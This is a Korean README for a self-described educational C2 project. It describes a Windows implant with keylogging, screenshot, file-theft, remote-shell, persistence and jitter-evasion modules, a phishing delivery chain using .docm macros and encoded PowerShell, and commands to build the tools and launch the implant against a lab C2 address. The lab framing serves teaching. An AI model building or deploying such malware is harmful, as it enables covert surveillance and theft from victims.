# Nightjar — Windows 10 피싱 C2 (교육용)

**실전처럼 작동하는 C2 를 만들어 보고, 코드 수준에서 설명하는 교육 프로젝트.**

## 시나리오

```
폐쇄망 (인터넷 없음)

  [공격자 PC]                    [피해자 PC (Windows 10)]
  C2 서버 (nightjar-c2.exe)      임플란트 (nightjar.exe)
  ┌─────────────────────┐       ┌─────────────────────┐
  │ Flask + TLS (443)   │◄─────►│ HTTPS beacon (5s)   │
  │ 웹 UI (브라우저)    │  LAN   │ sysinfo/keylog/     │
  │ 명령 전송/결과 확인  │       │ file/proc/screenshot│
  └─────────────────────┘       └─────────────────────┘
        192.168.1.10:8443            192.168.1.20
```

- **공격자 PC**: C2 서버 실행 + 브라우저로 웹 UI 접속
- **피해자 PC**: 임플란트 .exe 실행 (실전에서는 .docm 매크로가 자동 실행, 교육에서는 직접 실행)
- **통신**: LAN 직결, HTTPS (TLS) + AES-256-GCM

## 왜 .exe 로 배포하나

실전에서는 .docm (매크로 Word 문서) 을 피싱메일로 보내지만,
교육 환경에서는 매크로가 막혀있거나 Word 가 없을 수 있다.
그래서 **임플란트 .exe 를 직접 실행**하는 시나리오를 쓴다.

실전 유포 경로 (참고):
```
피싱메일 → .docm 첨부 → "콘텐츠 허용" 클릭
  → VBA 매크로 → PowerShell -enc (base64)
  → 임플란트 .exe 메모리 로드 → C2 체크인
```

## 프로젝트 구조

```
nightjar/
├── README.md                  ← 이 파일
├── docs/
│   └── walkthrough.md         교육용 코드 설명 (아키텍처 + 핵심 코드)
├── c2/
│   ├── server.py              C2 서버 (Flask + TLS)
│   ├── crypto.py              AES-256-GCM
│   ├── protocol.py            명령/응답 스키마
│   └── templates/
│       └── admin.html         공격자 웹 UI
├── implant/
│   ├── main.py                진입점 (--c2-url 인자)
│   ├── beacon.py              메인 루프 (C2 통신)
│   ├── crypto.py              AES-256-GCM (C2와 공용)
│   ├── protocol.py            명령/응답 스키마
│   └── modules/
│       ├── sysinfo.py         시스템 정보
│       ├── keylog.py          키로깅 (WH_KEYBOARD_LL)
│       ├── files.py           파일 목록/읽기/다운로드
│       ├── process.py         프로세스 목록/종료
│       ├── screenshot.py      스크린샷
│       └── persist.py         유지 (Run 키)
├── build/
│   ├── build_c2.sh            C2 .exe 빌드 (Windows)
│   └── build_implant.sh       임플란트 .exe 빌드 (Windows)
├── demo/
│   └── demo.sh                시연 자동화 스크립트
└── tests/
    └── test_integration.py    통합 테스트
```

## 명령 목록

| 명령 | 설명 | 시연 포인트 |
|------|------|------------|
| `sysinfo` | OS, IP, 사용자, 호스트명 | "피해자 정보를 이렇게 뽑습니다" |
| `screenshot` | 현재 화면 PNG | "지금 보고 있는 화면이 여기 있습니다" |
| `keylog_start` / `keylog_stop` | 키로깅 시작/중지 | "이메일 입력하는 동안 키를 이렇게 잡습니다" |
| `file_list` | 디렉토리 목록 | "문서 폴더에 뭐가 있는지 보입니다" |
| `file_read` | 파일 내용 | "이 파일 내용을 이렇게 빼옵니다" |
| `proc_list` | 프로세스 목록 | "지금 뭐가 돌아가는지 보입니다" |
| `shell` | 명령 실행 | "원격에서 명령을 이렇게 돌립니다" |
| `persist` | Run 키 등록 | "재부팅 후에도 이렇게 살아있습니다" |
| `sleep` / `jitter` | 슬립 간격 조절 | "이렇게 흔적을 줄입니다" |

## 사용법

**폐쇄망 안 빌드 + 시연 절차는 [DEPLOY.md](DEPLOY.md) 를 참고.**
단계별 체크리스트로 되어 있어 순서대로 하면 된다.

요약:

```bash
# [인터넷 PC] 오프라인 패키지 준비
./build/fetch_offline.sh amd64
# → build/offline-pkg/ (USB 로 복사)

# [폐쇄망 PC] USB 에서 풀고 빌드
cd C:\nightjar
./build/build_offline.sh
# → dist/nightjar-c2.exe + dist/nightjar.exe

# [공격자 PC] C2 기동
dist/nightjar-c2.exe --port 8443 --no-tls

# [피해자 PC] 임플란트 기동
dist/nightjar.exe --c2-url http://192.168.1.10:8443

# [공격자 PC] 브라우저
http://192.168.1.10:8443
```

## 보안 설계

| 레이어 | 방법 |
|--------|------|
| 전송 | TLS 1.2+ (self-signed 인증서, 폐쇄망이라 CA 불필요) |
| 페이로드 | AES-256-GCM (세션 키, 첫 체크인 때 교환) |
| 슬립 | 5s ± 20% jitter (고정 주파수 회피) |
| 재연결 | 지수 백오프 (1s → 2s → ... → 60s) |
| 프로세스 | PyInstaller -F -w (단일 파일, GUI 없음) |

## 교육 포인트

1. **C2 프로토콜**: HTTPS + AES-GCM 이중 암호화
2. **임플란트 아키텍처**: 모듈형 (sysinfo, keylog, file, proc, screenshot, persist)
3. **유포 벡터**: .docm 매크로 → PowerShell → 메모리 실행
4. **유지**: Run 키 + Startup 폴더
5. **은폐**: jitter, 프로세스명, 단일 파일

자세한 코드 설명은 [docs/walkthrough.md](docs/walkthrough.md) 를 참고.
